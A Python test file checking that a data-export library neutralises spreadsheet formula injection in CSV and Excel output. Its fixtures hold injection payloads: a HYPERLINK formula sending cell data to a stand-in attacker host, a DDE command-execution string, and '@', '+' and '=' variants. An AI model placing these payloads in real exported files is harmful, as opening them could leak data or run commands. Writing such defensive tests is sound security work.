"""R3-A / SEC-010: exported text cells cannot run as spreadsheet formulas.

Oracles: the CSV is read back with the standard-library ``csv`` module and the
workbook with ``openpyxl``; the expected cells are written out by hand from the
literal frame below, not computed by the code under test.
"""

from __future__ import annotations

import io

import csv
from pathlib import Path

import pandas as pd
import pytest

from aidatasetkit.core.exceptions import ValidationError
from aidatasetkit.visualization.exports import (
    FORMULA_PREFIXES,
    export_csv,
    export_excel,
    neutralize_formula_text,
)

EVIL = [
    '=HYPERLINK("http://attacker.invalid/?d="&B2,"click")',
    "+cmd|' /C calc'!A0",
    "@SUM(1+1)",
    "-2+3",
    "\t=1+1",
    "\r=1+1",
    "＝1+1",  # full-width equals
    "plain",
    "-5",  # a plain number in text cannot be a formula
    "+1.5e3",
]
ESCAPED = [
    '\'=HYPERLINK("http://attacker.invalid/?d="&B2,"click")',
    "'+cmd|' /C calc'!A0",
    "'@SUM(1+1)",
    "'-2+3",
    "'\t=1+1",
    "'\r=1+1",
    "'＝1+1",
    "plain",
    "-5",
    "+1.5e3",
]


def frame() -> pd.DataFrame:
    return pd.DataFrame(
        {
            "text": EVIL,
            "ints": [-1, -2, 3, -4, 5, 6, -7, 8, 9, -10],
            "floats": [-0.5, 1.5, -2.25, 0.0, -1e-3, 2.0, -3.0, 4.0, 5.0, -6.5],
            "mixed": [-3, "=1", 2.5, "x", -1, None, "-", "@", 0, "ok"],
        }
    )


def read_csv(path: Path) -> list[list[str]]:
    with path.open(newline="", encoding="utf-8") as handle:
        return list(csv.reader(handle))


def test_csv_escapes_formula_text_and_keeps_numbers(tmp_path: Path) -> None:
    source = frame()
    snapshot = source.copy(deep=True)
    result = export_csv(source, tmp_path / "o.csv")
    rows = read_csv(tmp_path / "o.csv")
    assert rows[0] == ["text", "ints", "floats", "mixed"]
    assert [r[0] for r in rows[1:]] == ESCAPED
    # Genuine negative numbers are written as numbers, untouched.
    assert [r[1] for r in rows[1:]] == ["-1", "-2", "3", "-4", "5", "6", "-7", "8", "9", "-10"]
    assert [float(r[2]) for r in rows[1:]] == [-0.5, 1.5, -2.25, 0.0, -1e-3, 2.0, -3.0, 4.0, 5.0, -6.5]
    assert [r[3] for r in rows[1:]] == ["-3", "'=1", "2.5", "x", "-1", "", "'-", "'@", "0", "ok"]
    # hand count: text 7 + mixed 3 ("=1", "-", "@")
    assert any("10 text cell(s)" in note for note in result.limitations)
    pd.testing.assert_frame_equal(source, snapshot)  # caller's frame unchanged


def test_csv_header_cells_are_escaped(tmp_path: Path) -> None:
    export_csv(pd.DataFrame({"=cmd": [1], "@x": ["a"], "ok": [-1]}), tmp_path / "o.csv")
    rows = read_csv(tmp_path / "o.csv")
    assert rows == [["'=cmd", "'@x", "ok"], ["1", "a", "-1"]]


def test_csv_category_and_string_dtypes(tmp_path: Path) -> None:
    data = pd.DataFrame(
        {
            "cat": pd.Categorical(["=a", "b", "=a"]),
            "s": pd.array(["+x", "y", None], dtype="string"),
        }
    )
    export_csv(data, tmp_path / "o.csv")
    rows = read_csv(tmp_path / "o.csv")
    assert rows[1:] == [["'=a", "'+x"], ["b", "y"], ["'=a", ""]]


def test_csv_opt_out_is_verbatim_and_says_so(tmp_path: Path) -> None:
    result = export_csv(pd.DataFrame({"t": ["=1+1"]}), tmp_path / "o.csv", neutralize_formulas=False)
    assert read_csv(tmp_path / "o.csv") == [["t"], ["=1+1"]]
    assert "disabled" in result.limitations[0]


def test_limitations_never_empty(tmp_path: Path) -> None:
    result = export_csv(pd.DataFrame({"t": ["a"]}), tmp_path / "o.csv")
    assert result.limitations and "0 text cell(s)" in result.limitations[0]


def test_neutralize_helper_contract() -> None:
    for prefix in FORMULA_PREFIXES:
        assert neutralize_formula_text(prefix + "x") == "'" + prefix + "x"
    for value in (-1, -1.5, None, True, "a=b", " =1", "-12", ".5", "-.5e-2"):
        assert neutralize_formula_text(value) == value


def test_export_rejects_non_frame(tmp_path: Path) -> None:
    with pytest.raises(ValidationError):
        export_csv([1, 2], tmp_path / "o.csv")  # type: ignore[arg-type]


def test_excel_text_cells_are_strings_not_formulas(tmp_path: Path) -> None:
    openpyxl = pytest.importorskip("openpyxl")
    source = frame()
    source.columns = ["=text", "ints", "floats", "mixed"]
    result = export_excel(source, tmp_path / "o.xlsx")
    # From bytes, so no file handle outlives the test (ResourceWarning on CI).
    sheet = openpyxl.load_workbook(io.BytesIO((tmp_path / "o.xlsx").read_bytes())).active
    rows = list(sheet.iter_rows())
    header = rows[0]
    assert header[0].value == "=text" and header[0].data_type == "s"
    for cell, expected in zip((r[0] for r in rows[1:]), EVIL):
        assert cell.data_type == "s", (cell.coordinate, cell.value)
        # Verbatim text, no apostrophe added. XML parsing normalises a bare CR to
        # LF on read-back (XML 1.0 end-of-line handling), independent of this code.
        assert cell.value == expected.replace("\r", "\n")
    assert all(cell.data_type != "f" for row in rows for cell in row)
    ints = [r[1] for r in rows[1:]]
    assert [c.value for c in ints] == [-1, -2, 3, -4, 5, 6, -7, 8, 9, -10]
    assert all(c.data_type == "n" for c in ints)
    assert [r[2].value for r in rows[1:]] == [-0.5, 1.5, -2.25, 0.0, -1e-3, 2.0, -3.0, 4.0, 5.0, -6.5]
    assert rows[1][3].value == -3 and rows[1][3].data_type == "n"
    assert rows[2][3].value == "=1" and rows[2][3].data_type == "s"
    # hand count: header 1 + text 7 + mixed 3
    assert "11 text cell(s)" in result.limitations[0]
